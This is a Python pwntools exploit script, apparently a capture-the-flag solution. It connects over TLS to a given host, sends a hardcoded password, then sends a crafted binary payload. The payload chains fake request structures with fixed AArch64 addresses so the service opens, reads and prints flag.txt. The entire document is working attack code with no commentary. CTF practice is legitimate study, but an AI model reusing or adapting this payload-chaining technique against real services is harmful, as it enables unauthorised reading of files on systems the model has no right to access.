#!/usr/bin/env python3
import argparse
from pwn import *

p = argparse.ArgumentParser()
p.add_argument("host")
p.add_argument("port", nargs="?", type=int, default=1337)
p.add_argument("--attempts", type=int, default=10)
a = p.parse_args()

context.arch = "aarch64"

REQ = 0x400560DC
ESCAPE = 0x40000FB8
EXIT = 0x40001268

NAME = b"flag.txt\x00"
NAME_OFF, BUF_OFF, READ_LEN, CHAIN_OFF = 88, 48, 40, 112
PAYLOAD_LEN = 184
OPEN, READ, WRITE0 = 1, 6, 4
FD = 1

PASSWORD = b"t0+r34ch+hw+h3av3n+y0u+n33d+t0+d13+f1rs7"

b = bytearray(256)
def put(off, val):
    b[off:off + 8] = p64(val)

put(0, REQ + NAME_OFF)
put(8, 0)
put(16, len(NAME) - 1)
put(24, FD)
put(32, REQ + BUF_OFF)
put(40, READ_LEN)
put(72, ESCAPE)
for i, (op, arg, nxt) in enumerate([
    (OPEN, REQ + 0, ESCAPE),
    (READ, REQ + 24, ESCAPE),
    (WRITE0, REQ + BUF_OFF, EXIT),
]):
    put(CHAIN_OFF + i * 24, op)
    put(CHAIN_OFF + i * 24 + 8, arg)
    put(CHAIN_OFF + i * 24 + 16, nxt)
b[NAME_OFF:NAME_OFF + len(NAME)] = NAME

for attempt in range(a.attempts):
    io = None
    try:
        io = remote(a.host, a.port, ssl=True)
        io.recvuntil(b"send request", timeout=8)
        io.sendline(PASSWORD)
        io.recvuntil(b"accepted", timeout=5)
        io.send(bytes(b[:PAYLOAD_LEN]) + b"\n")
        out = io.recvuntil(b"}", timeout=2)
    except Exception:
        out = b""
    finally:
        if io is not None:
            io.close()
    if b"nite{" in out:
        print(out.decode(errors="replace"))
        break
else:
    print("failed")
